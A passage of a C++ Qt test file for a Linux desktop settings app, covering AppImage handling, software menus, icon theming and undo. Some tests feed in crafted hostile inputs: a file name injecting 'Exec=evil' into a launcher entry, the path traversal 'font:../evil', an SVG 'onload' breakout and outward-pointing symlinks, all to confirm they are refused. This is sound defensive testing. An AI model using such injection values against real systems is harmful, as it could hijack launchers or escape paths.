        QCOMPARE(Store::appImageName("/a/atomic-chat-2.3.5-linux-x86_64.AppImage"), QString("Atomic Chat"));
        QCOMPARE(Store::appImageName("/a/LM-Studio-0.3.5-x86_64.AppImage"), QString("LM Studio"));
        QCOMPARE(Store::appImageName("/a/lichii-linux-x86_64.appimage"), QString("Lichii"));
        QCOMPARE(Store::appImageName("/a/Fresh-v1.0.AppImage"), QString("Fresh"));
        QCOMPARE(Store::appImageName("/a/kdenlive_24.12_amd64.AppImage"), QString("Kdenlive"));
        QCOMPARE(Store::appImageName("/a/x86_64.AppImage"), QString("x86_64"));
    }

    void appImagesSettingsNamedByTheirFileGetTheirAppName() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        const QString ours = paths.home + "/Applications/atomic-chat-2.3.5-linux-x86_64.AppImage";
        const QString theirs = paths.home + "/Applications/other-1.0.AppImage";
        writeText(ours, fakeElf(""));
        writeText(theirs, fakeElf(""));
        const QString ourEntry = paths.data + "/applications/appimage-atomic-chat.desktop";
        writeText(ourEntry, "[Desktop Entry]\nType=Application\nName=atomic-chat-2.3.5-linux-x86_64\nExec=\"" + ours.toUtf8()
                  + "\" %U\nX-Den-AppImage=true\n");
        writeText(paths.data + "/applications/other.desktop", "[Desktop Entry]\nName=other-1.0\nExec=\"" + theirs.toUtf8() + "\"\n");
        writeText(paths.downloads + "/new-tool-2.0-x86_64.AppImage", fakeElf(""));
        Store store(paths, sys.exec());
        QStringList names;
        for (const QVariant &v : store.list("appimages").toList())
            names << v.toMap().value("name").toString();
        names.sort();
        QCOMPARE(names, (QStringList{"Atomic Chat", "New Tool", "other-1.0"}));
        // The launcher shows the same name: the entry Settings wrote is fixed,
        // and someone else's is left alone.
        QVERIFY(readText(ourEntry).contains("\nName=Atomic Chat\n"));
        QVERIFY(readText(paths.data + "/applications/other.desktop").contains("Name=other-1.0\n"));
    }

    void anAddedAppImageMovesToApplicationsAndTheLauncher() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        const QString from = paths.downloads + "/Fresh-1.0.AppImage";
        writeText(from, fakeElf(""));
        writeText(paths.downloads + "/fake.AppImage", "not one");
        Store store(paths, sys.exec());
        QVERIFY(!store.act("appimage.add", {paths.downloads + "/fake.AppImage"}).isEmpty());
        QCOMPARE(store.act("appimage.add", {from}), QString());
        const QString to = paths.home + "/Applications/Fresh-1.0.AppImage";
        QVERIFY(!QFileInfo::exists(from));
        QVERIFY(QFileInfo(to).isExecutable());
        // Nothing could be extracted here, so the name comes from the file's.
        const QString entry = readText(paths.data + "/applications/appimage-fresh-1.0.desktop");
        QVERIFY(entry.contains("Name=Fresh\n"));
        QVERIFY(entry.contains("Exec=\"" + to + "\" %U"));
        QVERIFY(entry.contains("X-Den-AppImage=true"));
        // Adding it again is refused rather than overwriting it.
        writeText(from, fakeElf(""));
        QVERIFY(!store.act("appimage.add", {from}).isEmpty());

        // Removing it trashes it and takes it out of the launcher.
        QCOMPARE(store.act("appimage.remove", {to}), QString());
        QVERIFY(sys.calls.contains("gio trash " + to));
        QVERIFY(!QFileInfo::exists(paths.data + "/applications/appimage-fresh-1.0.desktop"));
        QVERIFY(!store.act("appimage.remove", {dir.path() + "/nowhere.AppImage"}).isEmpty());
    }

    void appImagesArePickedWithoutAnExtensionFilter() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        // One named the usual way, one with no extension at all.
        writeText(paths.downloads + "/Tool-1.0.AppImage", fakeElf(""));
        writeText(paths.downloads + "/Bare", fakeElf(""));
        sys.answer("reynard-file-select --title Choose AppImages --multiple",
                   (paths.downloads + "/Tool-1.0.AppImage\n" + paths.downloads + "/Bare\n").toUtf8());
        Store store(paths, sys.exec());
        QCOMPARE(store.act("appimage.add", {}), QString());
        QVERIFY(QFileInfo::exists(paths.home + "/Applications/Tool-1.0.AppImage"));
        QVERIFY(QFileInfo::exists(paths.home + "/Applications/Bare"));
        QVERIFY(!sys.calls.filter("reynard-file-select").first().contains("--extensions"));

        // Whatever else is picked is refused.
        writeText(paths.downloads + "/notes.txt", "hello");
        sys.answer("reynard-file-select --title Choose AppImages --multiple", (paths.downloads + "/notes.txt\n").toUtf8());
        QVERIFY(store.act("appimage.add", {}).contains("not an AppImage"));
        QVERIFY(QFileInfo::exists(paths.downloads + "/notes.txt"));
    }

    void aDownloadedVersionIsMatchedToTheOneAddedAndReplacesIt() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        const QString tool = paths.home + "/Applications/tool-1.0-x86_64.AppImage";
        writeText(tool, fakeElf("gh-releases-zsync|Me|tool|latest|tool-*.zsync"));
        writeText(paths.data + "/applications/appimage-tool-1.0-x86_64.desktop",
                  "[Desktop Entry]\nName=Tool\nExec=\"" + tool.toUtf8() + "\" %U\nX-AppImage-Version=1.0\nX-Den-AppImage=true\n");
        writeText(paths.home + "/Applications/Other-1.0.AppImage", fakeElf(""));
        // By who publishes it, whatever the file is called.
        writeText(paths.downloads + "/Tool_v1.2_amd64.AppImage", fakeElf("gh-releases-zsync|me|tool|latest|tool-*.zsync"));
        // The same name, but someone else's project: not a version of it.
        writeText(paths.downloads + "/tool-2.0-x86_64.AppImage", fakeElf("gh-releases-zsync|fork|tool|latest|tool-*.zsync"));
        // No update information: by the name without version and architecture.
        writeText(paths.downloads + "/Other-0.9-linux-x86_64.AppImage", fakeElf(""));
        Store store(paths, sys.exec());
        QHash<QString, QVariantMap> byFile;
        for (const QVariant &v : store.list("appimages").toList())
            byFile.insert(QFileInfo(v.toMap().value("path").toString()).fileName(), v.toMap());
        QCOMPARE(byFile["Tool_v1.2_amd64.AppImage"].value("replaces").toString(), tool);
        QCOMPARE(byFile["Tool_v1.2_amd64.AppImage"].value("compare").toString(), QString("newer"));
        QCOMPARE(byFile["Tool_v1.2_amd64.AppImage"].value("replacesVersion").toString(), QString("1.0"));
        QVERIFY(!byFile["tool-2.0-x86_64.AppImage"].contains("replaces"));
        QCOMPARE(byFile["Other-0.9-linux-x86_64.AppImage"].value("replaces").toString(), paths.home + "/Applications/Other-1.0.AppImage");
        QCOMPARE(byFile["Other-0.9-linux-x86_64.AppImage"].value("compare").toString(), QString("older"));

        // Nothing checked where the download came from, and the list says so.
        QCOMPARE(byFile["Tool_v1.2_amd64.AppImage"].value("verified"), QVariant(false));

        QVERIFY(!store.act("appimage.replace", {paths.downloads + "/tool-2.0-x86_64.AppImage", "unverified"}).isEmpty());
        // Replacing needs saying so; without it nothing moves.
        QVERIFY(!store.act("appimage.replace", {paths.downloads + "/Tool_v1.2_amd64.AppImage"}).isEmpty());
        QVERIFY(QFileInfo::exists(paths.downloads + "/Tool_v1.2_amd64.AppImage"));
        QVERIFY(!sys.calls.contains("gio trash " + tool));
        QCOMPARE(store.act("appimage.replace", {paths.downloads + "/Tool_v1.2_amd64.AppImage", "unverified"}), QString());
        // The old one went to the trash; the new one has its name and a launcher entry.
        QVERIFY(sys.calls.contains("gio trash " + tool));
        const QString fresh = paths.home + "/Applications/Tool_v1.2_amd64.AppImage";
        QVERIFY(QFileInfo(fresh).isExecutable());
        QVERIFY(!QFileInfo::exists(paths.downloads + "/Tool_v1.2_amd64.AppImage"));
        QVERIFY(!QFileInfo::exists(paths.data + "/applications/appimage-tool-1.0-x86_64.desktop"));
        QVERIFY(readText(paths.data + "/applications/appimage-tool_v1.2_amd64.desktop").contains("Exec=\"" + fresh + "\" %U"));
    }

    // The name and icon come out of the squashfs after the runtime, read by
    // unsquashfs: the AppImage itself never runs.
    void anAppImageIsReadWithoutRunningIt() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        const QByteArray runtime = fakeElf("");
        const QString image = paths.home + "/Applications/Tool-1.0.AppImage";
        writeText(image, runtime + "hsqs" + QByteArray(60, '\0'));
        writeText(dir.path() + "/secret.desktop", "[Desktop Entry]\nName=Secret\n");
        writeText(dir.path() + "/outside/icon.png", "not theirs");
        // What unsquashfs would write: a .desktop that is a link out, the real
        // one, and a .DirIcon that is a link to the icon inside.
        sys.onRun = [&](const QString &program, const QStringList &args) {
            if (program != "unsquashfs")
                return;
            const QString root = args.value(args.indexOf("-d") + 1);
            QDir().mkpath(root);
            const QStringList patterns = args.mid(args.indexOf(image) + 1);
            if (patterns.contains("*.desktop")) {
                QFile::link(dir.path() + "/secret.desktop", root + "/a-link.desktop");
                writeText(root + "/tool.desktop", "[Desktop Entry]\nName=Real Tool\nComment=Bad\\nKey=1\n");
                QFile::link("usr/share/icons/tool.png", root + "/.DirIcon");
            } else if (patterns == QStringList{"usr/share/icons/tool.png"}) {
                writeText(root + "/usr/share/icons/tool.png", "png");
            }
        };
        Store store(paths, sys.exec());
        QCOMPARE(store.act("appimage.integrate", {image}), QString());
        QVERIFY(sys.calls.filter("--appimage-extract").isEmpty());
        const QStringList unsquashfs = sys.calls.filter(QRegularExpression("^unsquashfs "));
        QCOMPARE(unsquashfs.size(), 2);
        QVERIFY2(unsquashfs[0].startsWith(QStringLiteral("unsquashfs -no-xattrs -o %1 -d ").arg(runtime.size())), qPrintable(unsquashfs[0]));
        QVERIFY(unsquashfs[0].endsWith(" " + image + " *.desktop .DirIcon"));
        QVERIFY(unsquashfs[1].endsWith(" " + image + " usr/share/icons/tool.png"));
        const QString entry = readText(paths.data + "/applications/appimage-tool-1.0.desktop");
        QVERIFY(entry.contains("\nName=Real Tool\n"));
        QVERIFY(!entry.contains("Secret"));
        // An escaped line break in a value is left out rather than passed on.
        QVERIFY(!entry.contains("Comment="));
        const QString icon = paths.data + "/icons/den-appimages/tool-1.0.png";
        QVERIFY(entry.contains("Icon=" + icon + "\n"));
        QCOMPARE(readText(icon), QString("png"));

        // An icon behind a folder that links out of the AppImage is not taken.
        sys.calls.clear();
        sys.onRun = [&](const QString &program, const QStringList &args) {
            const QString root = args.value(args.indexOf("-d") + 1);
            QDir().mkpath(root);
            const QStringList patterns = args.mid(args.indexOf(image) + 1);
            if (program == "unsquashfs" && patterns.contains(".DirIcon"))
                QFile::link("share/icon.png", root + "/.DirIcon");
            else if (program == "unsquashfs")
                QFile::link(dir.path() + "/outside", root + "/share");
        };
        QFile::remove(icon);
        QCOMPARE(store.act("appimage.integrate", {image}), QString());
        QCOMPARE(sys.calls.filter(QRegularExpression("^unsquashfs ")).size(), 2);
        QVERIFY(readText(paths.data + "/applications/appimage-tool-1.0.desktop").contains("Icon=application-x-executable\n"));
        QVERIFY(!QFileInfo::exists(icon));

        // Without unsquashfs, it says so.
        sys.onRun = nullptr;
        sys.prefixAnswers.insert("unsquashfs", ProcResult{false, -1, {}, {}});
        QVERIFY(store.act("appimage.integrate", {image}).contains("unsquashfs"));
    }

    // A file name can't add lines to the launcher entry, and a % in it is
    // not a field code.
    void anAppImagesNameCannotRewriteItsLauncherEntry() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        const QString bad = paths.home + "/Applications/Tool\nExec=evil\n.AppImage";
        writeText(bad, fakeElf(""));
        Store store(paths, sys.exec());
        QVERIFY(!store.act("appimage.integrate", {bad}).isEmpty());
        QVERIFY(QDir(paths.data + "/applications").entryList({"*.desktop"}, QDir::Files).isEmpty());
        const QString downloaded = paths.downloads + "/Other\r1.0.AppImage";
        writeText(downloaded, fakeElf(""));
        QVERIFY(!store.act("appimage.add", {downloaded}).isEmpty());
        QVERIFY(QFileInfo::exists(downloaded));

        const QString odd = paths.home + "/Applications/100%-tool.AppImage";
        writeText(odd, fakeElf(""));
        QCOMPARE(store.act("appimage.integrate", {odd}), QString());
        const QString entry = readText(paths.data + "/applications/appimage-100--tool.desktop");
        QVERIFY2(entry.contains("\nExec=\"" + paths.home + "/Applications/100%%-tool.AppImage\" %U\n"), qPrintable(entry));
        QVERIFY(entry.contains("\nTryExec=" + odd + "\n"));
        // And it is still recognized as the entry for that file.
        bool integrated = false;
        for (const QVariant &v : store.list("appimages").toList())
            if (v.toMap().value("path") == odd)
                integrated = v.toMap().value("integrated").toBool();
        QVERIFY(integrated);
    }

    void appImageUpdatesAreFoundByTheReleasesChecksum() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        const QString image = paths.home + "/Applications/Tool.AppImage";
        const QByteArray bytes = fakeElf("gh-releases-zsync|me|tool|latest|Tool-*-x86_64.AppImage.zsync");
        writeText(image, bytes);
        const QString sha1 = QString::fromLatin1(QCryptographicHash::hash(bytes, QCryptographicHash::Sha1).toHex());
        sys.answer("curl -fsSL --proto =https --proto-redir =https --max-time 20 -H Accept: application/vnd.github+json https://api.github.com/repos/me/tool/releases/latest",
                   "{\"assets\": [{\"name\": \"Tool-2.0-x86_64.AppImage\", \"browser_download_url\": \"https://github.com/me/tool/releases/download/v2/Tool-2.0-x86_64.AppImage\"},"
                   " {\"name\": \"Tool-2.0-x86_64.AppImage.zsync\", \"browser_download_url\": \"https://github.com/me/tool/releases/download/v2/Tool-2.0-x86_64.AppImage.zsync\"}]}");
        const QString zsync = "curl -fsSL --proto =https --proto-redir =https --max-time 20 -r 0-4095 https://github.com/me/tool/releases/download/v2/Tool-2.0-x86_64.AppImage.zsync";
        sys.answer(zsync, "zsync: 0.6.2\nFilename: Tool-2.0-x86_64.AppImage\nURL: Tool-2.0-x86_64.AppImage\nSHA-1: 0123abcd\n\n" "\x01\x02" "binary");
        Store store(paths, sys.exec());
        QStringList command;
        // Without a check yet (from the command line), it checks first.
        QCOMPARE(store.appImageUpdateCommand(image, command), QString());
        command.clear();

        QVariantMap found = store.list("appimageUpdates").toMap().value(image).toMap();
        QCOMPARE(found.value("status").toString(), QString("available"));
        QCOMPARE(found.value("url").toString(), QString("https://github.com/me/tool/releases/download/v2/Tool-2.0-x86_64.AppImage"));
        QCOMPARE(store.appImageUpdateCommand(image, command), QString());
        QCOMPARE(command.first(), QString("reynard-launch-floating-terminal-with-presentation"));
        QVERIFY(command.last().contains("sha1sum -c"));
        // The download can't be sent to plain http by a redirect either.
        QVERIFY(command.last().contains("curl -fL --proto =https --proto-redir =https "));
        for (const QString &call : sys.calls.filter(QRegularExpression("^curl ")))
            QVERIFY2(call.startsWith("curl -fsSL --proto =https --proto-redir =https "), qPrintable(call));
        QVERIFY(command.last().contains("'0123abcd  " + paths.home + "/Applications/.Tool.AppImage.part'"));

        // The same checksum as the file here: up to date.
        sys.answer(zsync, "SHA-1: " + sha1.toUtf8() + "\nURL: Tool-2.0-x86_64.AppImage\n\n");
        found = store.list("appimageUpdates").toMap().value(image).toMap();
        QCOMPARE(found.value("status").toString(), QString("current"));
        QVERIFY(!store.appImageUpdateCommand(image, command).isEmpty());

        // GitHub out of reach.
        sys.answer("curl -fsSL --proto =https --proto-redir =https --max-time 20 -H Accept: application/vnd.github+json https://api.github.com/repos/me/tool/releases/latest", "", 22);
        QCOMPARE(store.list("appimageUpdates").toMap().value(image).toMap().value("status").toString(), QString("unreachable"));
    }

    void defaultAppsOfferWhatIsInstalled() {
        QTemporaryDir dir;
        FakeSystem sys;
        // Installed is the command Reynard's default-app scripts look for.
        for (const char *command : {"kitty", "subl", "firefox", "stash"}) {
            const QString path = dir.path() + "/bin/" + QString::fromUtf8(command);
            writeText(path, "#!/bin/sh\n");
            QFile::setPermissions(path, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
        }
        // A Flatpak editor has no native command, but counts as installed,
        // as the launcher finds it.
        for (const char *app : {"com.visualstudio.code", "dev.zed.Zed"})
            QVERIFY(QDir().mkpath(dir.path() + "/data/flatpak/app/" + QString::fromUtf8(app)));
        const QByteArray path = qgetenv("PATH");
        const QByteArray dataHome = qgetenv("XDG_DATA_HOME");
        qputenv("PATH", (dir.path() + "/bin").toUtf8());
        qputenv("XDG_DATA_HOME", (dir.path() + "/data").toUtf8());
        Store store(pathsIn(dir), sys.exec());
        const QVariantMap apps = store.list("defaultApps").toMap();
        qputenv("PATH", path);
        qputenv("XDG_DATA_HOME", dataHome);
        QCOMPARE(apps.value("terminal").toStringList(), QStringList{"kitty"});
        QCOMPARE(apps.value("editor").toStringList(), (QStringList{"code", "zed", "sublime"}));
        QCOMPARE(apps.value("browser").toStringList(), QStringList{"firefox"});
        QCOMPARE(apps.value("files").toStringList(), QStringList{"stash"});
    }

    void appsAreInstalledAndRemovedOnlyTheMenusWay() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/reynard/default/reynard/reynard-menu.jsonc",
                  "{\n"
                  "  \"install.browser.zen\": {\"label\":\"Zen\",\"action\":\"reynard-software install zen\",\"disabled\":\"[[ -d $HOME/.local/share/flatpak/app/app.zen_browser.zen ]]\"},\n"
                  "  \"remove.browser.zen\": {\"label\":\"Zen\",\"action\":\"reynard-software remove zen\"},\n"
                  "  \"install.ai.cli.codex\": {\"label\":\"Codex\",\"action\":\"reynard-software install codex\",\"disabled\":\"reynard-cmd-present codex\"},\n"
                  "  \"remove.ai.cli.codex\": {\"label\":\"Codex\",\"action\":\"reynard-software remove codex\",\"when\":\"reynard-cmd-present codex\"},\n"
                  "  \"install.terminal.kitty\": {\"label\":\"Kitty\",\"action\":\"k\",\"disabled\":\"reynard-cmd-present kitty\"},\n"
                  "  \"install.terminal.foot\": {\"label\":\"Foot\",\"action\":\"f\",\"disabled\":\"reynard-cmd-present foot\"},\n"
                  "  \"install.browser\": {\"label\":\"Browser\"},\n"
                  "  \"learn.hyprland\": {\"label\":\"Hyprland\",\"action\":\"xdg-open https://wiki.hypr.land\"}\n"
                  "}\n");
        // Kitty is the terminal in use.
        sys.answer("reynard-default-terminal", "kitty\n");
        Store store(pathsIn(dir), sys.exec());
        QStringList command;
        QCOMPARE(store.softwareCommand("software.run", "install.browser.zen", command), QString());
        QCOMPARE(command, (QStringList{"bash", "-c", "reynard-software install zen"}));
        command.clear();
        QCOMPARE(store.softwareCommand("software.run", "remove.browser.zen", command), QString());
        QCOMPARE(command.last(), QString("reynard-software remove zen"));
        command.clear();
        QCOMPARE(store.softwareCommand("software.run", "install.ai.cli.codex", command), QString());
        QCOMPARE(command, (QStringList{"bash", "-c", "reynard-software install codex"}));
        command.clear();
        QCOMPARE(store.softwareCommand("software.run", "remove.ai.cli.codex", command), QString());
        QCOMPARE(command.last(), QString("reynard-software remove codex"));
        command.clear();
        // Agents install and remove through their menu pairs; there is no
        // Settings-side drop for them, and legacy setup items do not run.
        QVERIFY(!store.softwareCommand("software.drop", "agent.codex", command).isEmpty());
        QVERIFY(!store.softwareCommand("software.run", "setup.default.agent.codex", command).isEmpty());
        // Only install and remove items, and only ones that do something.
        QVERIFY(!store.softwareCommand("software.run", "learn.hyprland", command).isEmpty());
        QVERIFY(!store.softwareCommand("software.run", "install.browser", command).isEmpty());
        QVERIFY(!store.softwareCommand("software.run", "install.nothing", command).isEmpty());

        command.clear();
        QVERIFY(!store.softwareCommand("software.drop", "terminal.foot", command).isEmpty());
        // Not one the menu can remove itself, and never the terminal in use.
        QVERIFY(!store.softwareCommand("software.drop", "browser.zen", command).isEmpty());
        QVERIFY(!store.softwareCommand("software.drop", "nope", command).isEmpty());
        QVERIFY(store.softwareCommand("software.drop", "terminal.kitty", command).contains("default terminal"));
    }

    void aBrokenMenuFileIsLeftAlone() {
        QTemporaryDir dir;
        FakeSystem sys;
        const QString menu = dir.path() + "/config/reynard/extensions/reynard-menu.jsonc";
        writeText(menu, "[1, 2]\n");
        Store store(pathsIn(dir), sys.exec());
        QVERIFY(!store.act("menu.hide", {"learn"}).isEmpty());
        QCOMPARE(readText(menu), QString("[1, 2]\n"));
    }

    // ---- The last menu items: clock, laptop screen, fonts, reminders, ... --------------
    void menuLeftoversBehaveLikeTheMenu() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        // Toggles that only flip run only when the state differs.
        QCOMPARE(store.write("display.laptopScreen", true), QString());
        QVERIFY(!sys.calls.join("|").contains("reynard-hyprland-monitor-internal toggle"));
        QCOMPARE(store.write("display.laptopScreen", false), QString());
        QVERIFY(sys.calls.contains("reynard-hyprland-monitor-internal toggle"));
        QCOMPARE(store.write("display.mirror", true), QString());
        QVERIFY(sys.calls.contains("reynard-hyprland-monitor-internal-mirror toggle"));
        sys.answer("reynard-bar get reynard.power showPercentage", "true");
        sys.calls.clear();
        QCOMPARE(store.write("bar.batteryPercentage", true), QString());
        QVERIFY(!sys.calls.join("|").contains("togglePercentage"));
        QCOMPARE(store.write("desktop.oneWindowRatio", true), QString());
        QVERIFY(sys.calls.contains("reynard-hyprland-toggle single-window-aspect-ratio on"));
        // Every clock style the menu offers.
        QCOMPARE(store.write("general.clockFormat", "yyyy-MM-dd HH:mm"), QString());
        QCOMPARE(store.write("general.clockVerticalFormat", "HH\nmm"), QString());
        QVERIFY(sys.calls.contains("reynard-bar set reynard.clock verticalFormat HH\nmm"));
        // Fonts and terminals only from the menu's own list.
        QCOMPARE(store.terminalCommand("font:iosevka"),
                 (QStringList{"reynard-software", "install", "font-iosevka"}));
        QVERIFY(store.terminalCommand("font:../evil").isEmpty());
        // Reminders, panels, and plugin copies are checked.
        QCOMPARE(store.act("reminder.set", {30, "Tea"}), QString());
        QVERIFY(sys.calls.contains("reynard-reminder 30 Tea"));
        QVERIFY(store.act("reminder.set", {5000, ""}).contains("24 hours"));
        QVERIFY(store.act("summon", {"reynard.anything"}).contains("Unknown panel"));
        QCOMPARE(store.act("summon", {"reynard.wifiqr"}), QString());
        QVERIFY(sys.calls.contains("reynard-shell shell summon reynard.wifiqr"));
        QVERIFY(store.act("plugin.clone", {"someone.widget"}).contains("Reynard's own"));
        QCOMPARE(store.act("plugin.clone", {"reynard.clock"}), QString());
        QVERIFY(sys.calls.contains("reynard-plugin-clone reynard.clock"));
    }

    // ---- Restore Defaults ------------------------------------------------------------
    void panesGoBackToWhatReynardShips() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/reynard/config/reynard/shell.json", R"({"idle":{"screensaver":150,"lock":300},"dock":{"pinned":["foot"]}})");
        writeText(dir.path() + "/config/reynard/shell.json", R"({"idle":{"screensaver":600,"lock":900}})");
        writeText(dir.path() + "/reynard/default/hypr/input.lua", "local non_latin_layouts =\n  \" ara ru \"\n");
        sys.answer("hyprctl -j getoption input:kb_layout", R"({"str":"us,ara"})");
        sys.answer("hyprctl -j getoption input:kb_options", R"({"str":"compose:ralt"})");
        sys.answer("reynard-bar get reynard.clock format", "h:mm AP");
        Store store(pathsIn(dir), sys.exec());

        // What would change is listed first, with the value it goes back to.
        const QVariantList lock = store.defaultsFor("lock");
        QCOMPARE(lock.size(), 2);
        QCOMPARE(lock[0].toMap().value("default").toDouble(), 150.0);
        QCOMPARE(store.resetPane("lock"), QString());
        QCOMPARE(store.read("lock.screensaverAfter").toInt(), 150);
        QCOMPARE(store.read("lock.lockAfter").toInt(), 300);

        // Reynard's keyboard options: Compose on Shift+Caps, and both Alts
        // to switch since Arabic can't type Latin.
        QCOMPARE(store.resetPane("keyboard"), QString());
        QCOMPARE(store.managedState().value("hypr").toObject().value("input:kb_options").toString(),
                 QString("reynard:shift_caps_compose,grp:alts_toggle"));

        // The bar goes back through Reynard's own reset; the clock too.
        QCOMPARE(store.resetPane("bar"), QString());
        QVERIFY(sys.calls.contains("reynard-bar defaults"));
        QCOMPARE(store.resetPane("general"), QString());
        QVERIFY(sys.calls.contains("reynard-bar set reynard.clock format dddd HH:mm"));
        // Personal settings are never part of a reset.
        QVERIFY(!sys.calls.join("|").contains("reynard-setup-hostname"));
        QVERIFY(store.managedState().value("hypr").toObject().value("input:kb_layout").isUndefined());
    }

    // ---- The app icon ----------------------------------------------------------------
    void iconFollowsTheThemeAndHooksThemeChanges() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("hyprctl -j getoption decoration:rounding", R"({"int":6})");
        writeText(dir.path() + "/state/reynard/current/theme/colors.toml", "foreground = \"#112233\"\n");
        // No icon set draws den.svg, so the themed icon is ours to write.
        writeText(dir.path() + "/state/reynard/current/icons.name", "original\n");
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        Store store(paths, sys.exec());
        QCOMPARE(store.writeThemedIcon(), QString());
        const QString svg = readText(dir.path() + "/data/icons/hicolor/scalable/apps/den.svg");
        QVERIFY(svg.contains(R"(fill="#112233" fill-opacity="0.07")"));
        QVERIFY(svg.contains(R"(fill="#112233" fill-opacity="0.8")"));
        QVERIFY(svg.contains(R"(rx="64.0")"));
        // The hook goes in through Reynard's own installer, once.
        QCOMPARE(store.ensureIconHook(), QString());
        QVERIFY(sys.calls.join("|").contains("reynard-hook-install theme-set "));
        writeText(dir.path() + "/config/reynard/hooks/theme-set.d/den-icon", "x");
        sys.calls.clear();
        QCOMPARE(store.ensureIconHook(), QString());
        QVERIFY(!sys.calls.join("|").contains("reynard-hook-install"));
        // A foreground that isn't a plain hex color never reaches the file:
        // the default color is drawn instead, or nothing at all.
        writeText(dir.path() + "/state/reynard/current/theme/colors.toml", "foreground = \"red\\\" onload\"\n");
        store.writeThemedIcon();
        QVERIFY(!readText(dir.path() + "/data/icons/hicolor/scalable/apps/den.svg").contains("onload"));
        writeText(dir.path() + "/state/reynard/current/theme/colors.toml", "foreground = \"red\"\n");
        QVERIFY(store.writeThemedIcon().contains("isn't a color"));
    }

    // An icon set in use owns the icon path by link, and the themed icon
    // writes nothing over it; our own file from before is removed.
    void iconSetOwnsTheThemedIcon() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("hyprctl -j getoption decoration:rounding", R"({"int":6})");
        writeText(dir.path() + "/state/reynard/current/theme/colors.toml", "foreground = \"#112233\"\n");
        writeText(dir.path() + "/state/reynard/current/icons.name", "papercraft\n");
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        Store store(paths, sys.exec());
        const QString icon = dir.path() + "/data/icons/hicolor/scalable/apps/den.svg";
        QDir().mkpath(QFileInfo(icon).absolutePath());

        // The set's icon, linked in: untouched, and no redraw is triggered.
        writeText(dir.path() + "/data/set-den.svg", "<svg>set</svg>");
        QVERIFY(QFile::link(dir.path() + "/data/set-den.svg", icon));
        QCOMPARE(store.writeThemedIcon(), QString());
        QVERIFY(QFileInfo(icon).isSymLink());
        QCOMPARE(readText(icon), QString("<svg>set</svg>"));
        QVERIFY(!sys.calls.join("|").contains("reynard-theme-set-icons"));
        QVERIFY(QFile::remove(icon));

        // Our generated icon from before the set owned the path: removed, and
        // the set drawn again so its own icon can take the path.
        writeText(icon, Store::iconSvg("#112233", 6).toUtf8());
        QCOMPARE(store.writeThemedIcon(), QString());
        QVERIFY(!QFile::exists(icon));
        QVERIFY(sys.calls.contains("reynard-theme-set-icons"));

        // A user's own icon is kept as it is.
        writeText(icon, "<svg>mine</svg>");
        QCOMPARE(store.writeThemedIcon(), QString());
        QCOMPARE(readText(icon), QString("<svg>mine</svg>"));
    }

    // ---- The window's backend -------------------------------------------------------------
    void backendShowsChangesAndUndoesThem() {
        QTemporaryDir dir;
        auto sys = std::make_shared<FakeSystem>();
        auto store = std::make_shared<Store>(pathsIn(dir), sys->exec());
        Backend backend(store);
        backend.refresh("desktop.borderSize");
        QTRY_VERIFY(backend.values().contains("desktop.borderSize"));
        const QVariant before = backend.values().value("desktop.borderSize");

        backend.set("desktop.borderSize", 4);
        QCOMPARE(backend.values().value("desktop.borderSize"), QVariant(4)); // shown at once
        QVERIFY(backend.canUndo());
        QTRY_VERIFY(backend.busy().isEmpty());
        QCOMPARE(store->managedState().value("hypr").toObject().value("general:border_size").toInt(), 4);

        backend.undo();
        QTRY_VERIFY(backend.busy().isEmpty());
        QVERIFY(backend.canRedo());
        // Nothing was known before, so undo hands the option back.
        QVERIFY(!before.isValid());
        QVERIFY(!store->managedState().value("hypr").toObject().contains("general:border_size"));
    }

    // ---- Following changes made elsewhere ---------------------------------------------------
    void watchedPathsNameTheirSettings() {
        QTemporaryDir dir;
        const Paths p = pathsIn(dir);
        const QList<WatchRule> rules = StateWatcher::rules(p);
        const QStringList all{"notifications.doNotDisturb", "appearance.animations", "appearance.corners",
                              "desktop.gaps", "lock.lockAfter", "bar.batteryPercentage", "sound.outputVolume",
                              "keyboard.repeatRate", "desktop.borderSize", "jill.voice", "jill.speak", "jill.screen",
                              "jill.keepListening", "jill.approveAloud", "jill.agent", "jill.ask",
                              "jill.memory", "jill.memoryAsk", "jill.historyDays"};
        QStringList ids, lists;
        StateWatcher::resolve(rules, all, p.state + "/reynard/notifications/quiet.json", ids, lists);
        QCOMPARE(ids, QStringList{"notifications.doNotDisturb"});

        // A toggle's file appearing in its directory.
        ids.clear();
        StateWatcher::resolve(rules, all, p.state + "/reynard/toggles/hypr/no-animations.lua", ids, lists);
        QVERIFY(ids.contains("appearance.animations"));
        QVERIFY(ids.contains("desktop.gaps"));
        QVERIFY(!ids.contains("notifications.doNotDisturb"));

        ids.clear();
        lists.clear();
        StateWatcher::resolve(rules, all, p.config + "/reynard/shell.json", ids, lists);
        QVERIFY(ids.contains("lock.lockAfter"));
        QVERIFY(ids.contains("bar.batteryPercentage"));
        QVERIFY(lists.contains("bar"));

        ids.clear();
        lists.clear();
        StateWatcher::resolve(rules, all, p.config + "/reynard/jill.json", ids, lists);
        QVERIFY(ids.contains("jill.voice"));
        QVERIFY(ids.contains("jill.speak"));
        QVERIFY(ids.contains("jill.screen"));
        QVERIFY(ids.contains("jill.keepListening"));
        QVERIFY(ids.contains("jill.ask"));
        QVERIFY(ids.contains("jill.historyDays"));
